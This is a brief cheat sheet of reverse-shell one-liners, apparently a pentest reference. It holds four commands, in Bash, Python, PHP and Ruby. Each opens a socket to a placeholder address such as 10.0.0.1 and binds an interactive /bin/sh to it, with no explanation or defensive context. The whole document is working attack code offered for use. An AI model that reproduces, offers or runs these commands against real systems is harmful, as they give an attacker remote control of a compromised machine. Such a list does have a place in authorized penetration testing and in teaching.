#  *Bash
### 
**bash -i >& /dev/tcp/10.0.0.10/8000 0>&1**

# *Python
**python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'**

# *Php
**php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'**

# *Ruby
**ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'**